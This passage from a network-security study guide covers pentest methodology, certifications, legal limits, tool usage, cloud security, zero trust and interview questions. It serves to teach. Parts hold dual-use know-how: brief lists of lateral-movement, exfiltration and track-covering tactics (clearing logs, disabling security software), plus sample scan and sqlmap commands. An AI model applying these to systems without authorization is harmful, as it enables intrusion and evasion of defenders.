- Tools: **LinPEAS**, **LinEnum**

**Windows:**
- Unquoted service paths
- AlwaysInstallElevated
- Token impersonation
- Kerberoasting
- Tools: **WinPEAS**, **PowerUp**, **BloodHound**

### Lateral Movement
- Pass-the-hash
- Pass-the-ticket
- RDP, SSH with stolen creds
- WMI / PsExec
- SMB shares

### Data Exfiltration
- Encrypted channels (HTTPS, DNS tunneling)
- Cloud uploads
- Stenography (hide in images)
- Slow exfiltration (avoid detection)

### Covering Tracks
- Clear logs
- Modify timestamps
- Delete tools used
- Disable security software

---

## 87. Penetration Testing Methodology

### Phases
1. **Pre-engagement** — scope, contracts, RoE
2. **Intelligence Gathering**
3. **Threat Modeling**
4. **Vulnerability Analysis**
5. **Exploitation**
6. **Post-Exploitation**
7. **Reporting**

### Types of pentest
- **Black box** — no info given (simulates external attacker)
- **Grey box** — partial info (simulates insider)
- **White box** — full info, source code (deep dive)

### Engagement types
- **External** — public-facing
- **Internal** — assume attacker is inside
- **Web application**
- **Mobile app**
- **API**
- **Wireless**
- **Social engineering**
- **Physical**
- **Red team** — adversary simulation (long, stealthy)
- **Purple team** — red + blue collaborate

### Standards/Frameworks
- **PTES** (Penetration Testing Execution Standard)
- **OSSTMM** (Open Source Security Testing Methodology)
- **OWASP Testing Guide**
- **NIST 800-115**

### Deliverables
- Executive summary
- Technical findings
- Risk ratings (CVSS scores)
- Reproduction steps
- Remediation recommendations
- Re-test results

---

## 88. Bug Bounties & Responsible Disclosure

**Find bugs, get paid (or recognized).**

### Major platforms
- **HackerOne** — biggest, runs programs for Uber, Twitter, etc.
- **Bugcrowd**
- **Intigriti**
- **YesWeHack**
- **Synack**

### Bounty examples
- Apple — up to **$2M** for iCloud RCE
- Google — up to **$1.5M** for Android exploits
- Microsoft — up to **$300K**
- Most companies — **$50 to $50K** depending on severity

### Responsible Disclosure
**Report → wait → publish** after fix or timeout.

**Project Zero (Google)** — 90 days then publish.

### Top hackers
Some make **millions** from bounties (whitehats).

### Getting started
1. Learn web security (PortSwigger Academy is free!)
2. Practice on **HackTheBox**, **TryHackMe**, **PortSwigger Labs**
3. Start with VDP programs (no money, build rep)
4. Progress to paid programs
5. Read disclosed reports on HackerOne

---

## 89. Certifications

| Cert | Level | Focus |
|------|-------|-------|
| **CompTIA Security+** | Entry | Foundations |
| **CompTIA Network+** | Entry | Networking |
| **CompTIA PenTest+** | Mid | Pentesting basics |
| **CEH** (Certified Ethical Hacker) | Mid | Multiple choice, broad |
| **OSCP** (Offensive Security Certified Pro) | Hands-on, intense | Penetration testing |
| **OSEP** | Advanced | Evasion, advanced pentesting |
| **OSWE** | Advanced | Web exploitation |
| **CISSP** | Senior | Management, broad InfoSec |
| **CISM** | Senior | Security management |
| **CISA** | Senior | Audit |
| **GIAC** (many: GPEN, GCIH, GCIA, GSEC) | Various | SANS, expensive but respected |
| **CRTP / CRTE** | Hands-on | AD pentesting |
| **eJPT** | Entry hands-on | INE, affordable |
| **PNPT** (TCM) | Mid hands-on | Affordable practical |
| **BTL1** | Entry blue team | Defensive |
| **CCNA Security** | Mid | Cisco networks |
| **AWS Security Specialty** | Senior | AWS |
| **Azure Security Engineer** | Mid | Azure |

### Beginner path
1. **CompTIA Security+** (cert + cert prep teaches you fundamentals)
2. **eJPT** or **TCM PNPT** (hands-on)
3. **OSCP** (the gold standard for pentesters)

### For management/CISO
**CISSP** is the standard.

---

## 90. Legal & Ethical Boundaries

### Laws (vary by country!)
- **CFAA** (US) — Computer Fraud and Abuse Act
- **Computer Misuse Act** (UK)
- **IT Act 2000** (India)
- **GDPR** (EU)

### Always required
- **Written permission** before testing
- **Scope defined** (in writing)
- **No data exfiltration** beyond proof
- **Don't destroy/modify** beyond necessary
- **Report findings to client first**

### Don't do these (even "curiously")
- ❌ Test systems you don't own without permission
- ❌ Scan random IPs on internet
- ❌ Try logins on random sites
- ❌ Use tools / techniques on production without auth
- ❌ Keep / share / sell data found

### Career advice
- **Build a home lab** — practice safely
- **Use CTF platforms** — HackTheBox, TryHackMe
- **Document everything** in your reports
- **Stay informed** — security news, blogs, podcasts
- **Network** — DEF CON, Black Hat, local meetups

---

# 9️⃣ TOOLS & PRACTICAL

---

## 91. Network Scanning Tools

### Nmap (THE tool)
```bash
nmap -sV -sC -O example.com    # comprehensive
nmap -p- -T4 example.com        # all ports, fast
nmap --script vuln example.com  # vulnerability scripts
```

### Masscan
**Internet-scale scanning.** Scan entire internet in 6 minutes.
```bash
masscan -p1-65535 1.0.0.0/8 --rate=1000000
```

### Zmap
Similar to Masscan. Academic.

### RustScan
Fast wrapper around Nmap.

---

## 92. Vulnerability Scanners

### Nessus
**Industry standard.** Commercial. Comprehensive.

### OpenVAS / Greenbone
Open source alternative.

### Qualys
SaaS vulnerability management.

### Nexpose / InsightVM (Rapid7)
Commercial enterprise.

### Nikto (web-specific)
```bash
nikto -h example.com
```

### Nuclei (modern)
**Template-based**, fast.
```bash
nuclei -u example.com -t cves/
```

---

## 93. Packet Analysis

### Wireshark
**GUI packet analyzer.** Indispensable for network troubleshooting/forensics.

Filters:
```
http              # HTTP traffic
http.request      # only HTTP requests
ip.addr == 1.2.3.4
tcp.port == 80
tcp.flags.syn == 1
```

### tcpdump
**CLI alternative.**
```bash
tcpdump -i any port 443
tcpdump -i eth0 host 1.2.3.4
tcpdump -w capture.pcap          # save for Wireshark
tcpdump -r capture.pcap          # read pcap
```

### tshark
Command-line Wireshark.

---

## 94. Exploitation Frameworks

### Metasploit
**Most popular exploitation framework.** Covered earlier.

### Cobalt Strike
**Commercial red team tool.** Often pirated by attackers.

### Empire
PowerShell post-exploitation.

### Sliver
Modern open-source Cobalt Strike alternative.

### Mythic
Open-source C2 framework.

---

## 95. Web Testing

### Burp Suite
**THE web pentesting tool.**

- **Proxy** — intercept HTTP traffic
- **Repeater** — modify and re-send requests
- **Intruder** — automated attacks
- **Scanner** (Pro only) — auto-find vulns
- **Decoder** — encode/decode

Free Community version + paid Pro (~$450/year).

### OWASP ZAP
Free alternative to Burp.

### sqlmap
**Automated SQL injection.**
```bash
sqlmap -u "http://example.com/?id=1" --dbs
```

### Dirbuster / gobuster / ffuf
**Directory/file brute-forcing.**
```bash
gobuster dir -u http://example.com -w wordlist.txt
ffuf -w wordlist.txt -u http://example.com/FUZZ
```

### Wfuzz
Generic fuzzer.

### Nikto, w3af
Web vulnerability scanners.

---

## 96. SIEM, IDS, IPS

### SIEM (Security Information and Event Management)
**Aggregate + analyze logs** from all systems.

- **Splunk** — most popular, expensive
- **Elastic Security (ELK)** — open source
- **IBM QRadar**
- **Microsoft Sentinel** (cloud-native)
- **Sumo Logic**
- **Wazuh** (open source)
- **Graylog**

### IDS / IPS
- **IDS (Intrusion Detection System)** — alerts on suspicious traffic
- **IPS (Intrusion Prevention System)** — also blocks

### Popular IDS/IPS
- **Snort** — classic, open source
- **Suricata** — modern, faster
- **Zeek / Bro** — network analysis framework
- **OSSEC** — host-based
- **Wazuh** — open source SIEM + HIDS

### EDR
Already covered (CrowdStrike, SentinelOne, Defender for Endpoint).

### SOAR (Security Orchestration, Automation, and Response)
Automate incident response.
- **Splunk SOAR (Phantom)**
- **Palo Alto XSOAR**
- **TheHive + Cortex** (open source)

---

# 🔟 MODERN TOPICS & INTERVIEW PREP

---

## 97. Cloud Security & DevSecOps

### Cloud Security
**Shared responsibility model:**
- **Cloud provider** secures the cloud (hardware, hypervisor)
- **You** secure what's in the cloud (your data, configs, apps)

### Common cloud misconfigurations
- Public S3 buckets / Azure blobs
- Open security groups (`0.0.0.0/0`)
- Hardcoded credentials in code
- No MFA on root accounts
- Excessive IAM permissions
- Unencrypted data
- Logs not enabled

### CSPM (Cloud Security Posture Management)
**Continuously check cloud config for security issues.**
- **Prisma Cloud** (Palo Alto)
- **Wiz**
- **Lacework**
- **AWS Security Hub, Azure Defender**
- **CloudSploit, Prowler** (open source)

### DevSecOps
**Shift security LEFT** — into development, not just operations.

Practices:
- **SAST** — static analysis of code (SonarQube, Snyk Code, Semgrep)
- **DAST** — dynamic testing (ZAP, Burp)
- **Dependency scanning** (Dependabot, Snyk)
- **Container scanning** (Trivy, Snyk, Aqua)
- **IaC scanning** (Checkov, tfsec)
- **Secret scanning** (TruffleHog, gitleaks)

### CI/CD Security
- Scan in pipeline
- Sign artifacts
- Don't store secrets in code
- Use vaults (HashiCorp Vault, AWS Secrets Manager)
- Limit pipeline permissions
- Audit logs

---

## 98. Zero Trust Architecture

**"Never trust, always verify."**

### Principles
- **Verify explicitly** — every request authenticated
- **Least privilege** — minimum access
- **Assume breach** — design as if attackers inside
- **Continuous verification**
- **Micro-segmentation**
- **Encrypt everywhere**

### Why zero trust
- Perimeter security failed (cloud, mobile, remote work)
- Insiders are threats too
- Lateral movement easy in flat networks

### Implementation
- **Identity** — strong auth (MFA, FIDO2)
- **Device** — verify health
- **Network** — encrypt, segment
- **Application** — protect each separately
- **Data** — classify, encrypt, control

### ZTNA (Zero Trust Network Access)
Replaces VPN. Grants access to specific apps, not the network.

### Vendors
- **Zscaler**, **Cloudflare Access**
- **Tailscale**, **Twingate**
- **Palo Alto Prisma Access**
- **Cisco Duo + Umbrella**
- **Microsoft Entra (Azure AD)**

### BeyondCorp (Google's model)
Pioneer of zero trust. Free to read about.

---

## 99. Common Interview Questions

> **Q: What is the CIA Triad?**
> A: Confidentiality (only authorized read), Integrity (data unchanged), Availability (accessible when needed). Core security principles.

> **Q: Symmetric vs asymmetric encryption?**
> A: Symmetric = same key (AES) — fast, used for bulk. Asymmetric = key pair (RSA, ECC) — slow, used for key exchange + signatures. Real systems hybrid: use asymmetric to exchange a symmetric key.

> **Q: How does TLS work?**
> A: Client and server exchange certificates and key shares. Use ECDHE to derive shared secret. Encrypt all further traffic with symmetric cipher (AES-GCM, ChaCha20). Provides confidentiality, integrity, authentication.

> **Q: What is a firewall?**
> A: Device/software that filters network traffic by rules. Types: packet filter (stateless), stateful, application-layer, NGFW (with DPI, IPS, etc.).

> **Q: Virus vs Worm vs Trojan?**
> A: Virus attaches to files, spreads when run. Worm self-replicates over network. Trojan disguises as legitimate software, no self-replication.

> **Q: What's ransomware? How to prevent?**
> A: Malware encrypts files, demands payment. Prevent: backup (offline, immutable!), patch, MFA on remote access, email filtering, EDR, network segmentation, user training.

> **Q: How does ARP spoofing work?**
> A: Attacker sends fake ARP replies claiming to own target IP (usually gateway). Victim caches false mapping. Now traffic goes through attacker → MITM. Defense: DAI, static ARP, encryption.

> **Q: What's the difference between WEP, WPA2, WPA3?**
> A: WEP — broken (1997). WPA — interim. WPA2 — standard until 2018, vulnerable to KRACK + offline dictionary on PSK. WPA3 — current, uses SAE, resistant to offline attacks.

> **Q: How does a VPN protect you?**
> A: Encrypted tunnel over untrusted network. Hides traffic from local network/ISP. Doesn't protect against malware/phishing. Doesn't hide from VPN provider.

> **Q: What is MFA?**
> A: Multi-Factor Authentication. Combines factors: something you know (password), have (token), are (biometric). Even if password leaks, attacker needs second factor.

> **Q: What is SQL injection? Prevention?**
> A: Inject malicious SQL via input. Prevent: parameterized queries, NEVER concat user input into SQL.

> **Q: What is XSS?**
> A: Cross-Site Scripting. Inject JS into page, runs in other users' browsers. Types: stored, reflected, DOM. Prevent: output encoding, CSP, HttpOnly cookies.

> **Q: What is DDoS?**
> A: Distributed Denial of Service — overwhelm target with traffic from many sources (often botnet). Volumetric, protocol, application-layer. Mitigate: CDN, rate limiting, scrubbing.

> **Q: How do you secure a server?**
> A: Patch OS regularly. Strong passwords + SSH keys + disable root login. Firewall (deny by default). Minimal services running. Logging + monitoring. Encrypted disk. Backup regularly.

> **Q: 3-2-1 backup rule?**
> A: 3 copies of data, on 2 different media, with 1 off-site. Modern adds: 1 immutable / air-gapped, 0 errors after verification.

> **Q: RPO vs RTO?**
> A: RPO (Recovery Point Objective) — how much data can you afford to lose? RTO (Recovery Time Objective) — how long can you afford downtime?

> **Q: What is OWASP Top 10?**
> A: List of most critical web vulnerabilities, updated periodically. Includes: Injection, Broken Auth, Sensitive Data Exposure, XXE, Broken Access Control, Security Misconfig, XSS, Insecure Deserialization, Components with Known Vulns, Insufficient Logging.

> **Q: What's penetration testing?**
> A: Authorized simulated attack to find vulnerabilities. Phases: recon, scanning, exploitation, post-exploitation, reporting. Black/grey/white box.

> **Q: SAST vs DAST?**
> A: SAST (Static) = analyze source code. DAST (Dynamic) = test running app. Both have pros and cons; use together.

> **Q: What is Zero Trust?**
> A: Security model: "never trust, always verify." Every request authenticated, least privilege, assume breach. Replaces perimeter security as primary defense.

> **Q: Explain defense in depth.**
> A: Multiple layers of security. Even if one fails, others protect. Physical → Perimeter → Network → Host → Application → Data.

> **Q: How does HTTPS work?**
> A: HTTP over TLS. TLS handshake exchanges certs, agrees on cipher, derives shared key. Then encrypts all traffic with symmetric cipher. Provides confidentiality, integrity, authentication.

> **Q: What's MITM?**
> A: Man-in-the-Middle. Attacker intercepts/modifies traffic between two parties. Examples: ARP spoofing, evil twin Wi-Fi, SSL stripping. Defense: HTTPS, HSTS, certificate pinning, VPN.

> **Q: How to detect a compromised system?**
> A: Unusual processes, network traffic, log entries, account activity, file changes, performance issues. Use EDR, SIEM, regular audits.

> **Q: Phishing — how to defend?**
> A: User training (#1), email filtering, SPF/DKIM/DMARC, MFA, reporting button, simulations, DNS filtering.

> **Q: What is privilege escalation?**
> A: Going from low to high privileges on a system. Vertical (user → root). Horizontal (one user → another). Tools: LinPEAS, WinPEAS.

> **Q: Public Wi-Fi safety?**
> A: Use VPN. Only HTTPS sites. Disable file sharing. Update OS/AV. Avoid sensitive actions (banking). Don't auto-join open networks.

---

## 100. Final Roadmap & Resources

### Roadmap

| Phase | Goal | Time |
|-------|------|------|
| 1 | Networking fundamentals (TCP/IP, OSI, DNS, HTTP) | 1-2 weeks |
| 2 | Security foundations (CIA, threats, attacks) | 1 week |
| 3 | Malware types + defenses | 1 week |
| 4 | Firewalls — hands-on (Windows, iptables, pfSense) | 1 week |
| 5 | Cryptography (symmetric, asymmetric, hashing, TLS) | 1-2 weeks |
| 6 | Authentication (passwords, MFA, SSO, OAuth) | 1 week |
| 7 | Common attacks (phishing, MITM, DDoS, SQLi, XSS) | 2 weeks |
| 8 | Penetration testing basics + tools (Nmap, Burp, Metasploit) | 2-3 weeks |
| 9 | Wireless + LAN security (ARP, Wi-Fi, VLANs) | 1 week |
| 10 | Backup & DR — design + test | 1 week |
| 11 | Cloud security, DevSecOps, Zero Trust | 1-2 weeks |
| 12 | CTF practice + build home lab + certification prep | ongoing |

### Books

**Foundations:**
- *The Web Application Hacker's Handbook* — Dafydd Stuttard (web pentesting bible)
- *Hacking: The Art of Exploitation* — Jon Erickson
- *The Tangled Web* — Michal Zalewski (web security)
- *Practical Malware Analysis* — Sikorski & Honig
- *Network Security Essentials* — William Stallings

**Pentesting:**
- *Penetration Testing* — Georgia Weidman
- *Red Team Field Manual (RTFM)*
- *Blue Team Field Manual (BTFM)*
- *The Hacker Playbook* — Peter Kim (series)
- *Black Hat Python / Black Hat Go*

**Crypto:**
- *Cryptography Engineering* — Ferguson, Schneier, Kohno
- *Serious Cryptography* — JP Aumasson

**Management:**
- *Security Engineering* — Ross Anderson (free PDF, classic)
- *The CISO Desk Reference Guide*

### Online Learning (Practice Platforms)

- **TryHackMe** — beginner-friendly CTFs (tryhackme.com)
- **HackTheBox** — intermediate-advanced (hackthebox.com)
- **PortSwigger Web Security Academy** — FREE, best web security training
- **PentesterLab** — paid, structured
- **VulnHub** — free vulnerable VMs
- **OverTheWire** — wargames (overthewire.org)
- **PicoCTF** — beginner CTFs
- **CTFtime** — list of live CTFs
- **Cybrary** — courses
- **SANS Cyber Aces** — free
- **Coursera, Udemy** — many courses

### Tools to Master

**Networking & Recon:**
- Nmap, Masscan, RustScan
- Wireshark, tcpdump
- Shodan, Censys
- theHarvester, Recon-ng

**Web:**
- Burp Suite (free Community)
- OWASP ZAP
- sqlmap
- gobuster, ffuf

**Exploitation:**
- Metasploit
- searchsploit

**Password:**
- Hashcat
- John the Ripper
- Hydra

**Forensics / Blue Team:**
- Wireshark
- Volatility (memory forensics)
- Autopsy (disk forensics)
- Splunk / ELK
- Snort / Suricata

**OS:**
- **Kali Linux** — pentesting distro
- **Parrot OS** — alternative
- **REMnux** — malware analysis
- **SANS SIFT** — DFIR

### Certifications Priority
1. **CompTIA Security+** — start here
2. **eJPT** or **TCM PNPT** — first hands-on
3. **OSCP** — gold standard
4. **CISSP** — for management

### Communities
- **r/netsec, r/AskNetsec** (Reddit)
- **r/HowToHack**
- **InfoSec Twitter** — many great practitioners
- **DEF CON** (Las Vegas, annual)
- **Black Hat** (annual)
- **BSides** (local conferences worldwide)
- **OWASP local chapters**
- **Discord servers** (TryHackMe, HackTheBox)

### Stay Updated
- **Hacker News** (news.ycombinator.com)
- **The Hacker News** (thehackernews.com)
- **Krebs on Security** (krebsonsecurity.com)
- **Bleeping Computer**
- **Schneier on Security**
- **Risky Business** podcast
- **Darknet Diaries** podcast (storytelling)
- **SANS Internet Storm Center**
- **CVE database** (NVD)

### Build a Home Lab
**Cheap home lab:**
- Old laptop / Raspberry Pi
- VirtualBox / VMware Workstation Player (free)
- Kali Linux VM
- Vulnerable VMs (Metasploitable, DVWA, OWASP Juice Shop)
- pfSense firewall VM

**Practice:**
- Set up your own networks
- Try attacks (in your lab only!)
- Configure firewalls, IDS, VPN
- Break and fix things

---

# 💪 NETWORK SECURITY MASTER MINDSET

> **Final advice for going from zero to mastery:**
>
> 1. **Security is a journey, not a destination.** Threats evolve daily.
> 2. **Defense in depth always.** Never rely on one control.
> 3. **The human is the weakest link.** Train, train, train.
> 4. **Patching is boring but essential.** 90% of breaches use known vulnerabilities.
> 5. **Backup or weep.** Test restores, not just backups.
> 6. **Assume breach.** Design as if attackers are already inside.
> 7. **Least privilege everywhere.** Most damage comes from over-permissioned accounts.
> 8. **MFA on everything.** Especially email + financial + admin.
> 9. **Encrypt at rest AND in transit.** No exceptions.
> 10. **Log everything.** You'll thank yourself during incidents.
> 11. **Practice incident response BEFORE you need it.**
> 12. **Open source matters.** Snort, Suricata, ZAP, OpenVAS — world-class free tools.
> 13. **The bad guys collaborate.** So should the good guys.
> 14. **Ethical hacking is hacking with a conscience.** Always get permission.
> 15. **The best security is invisible** — protects without getting in the way.
>
> **Master Network Security and you protect what matters — businesses, lives, democracies, the future.**
> **Now go defend something.** 🔒🚀
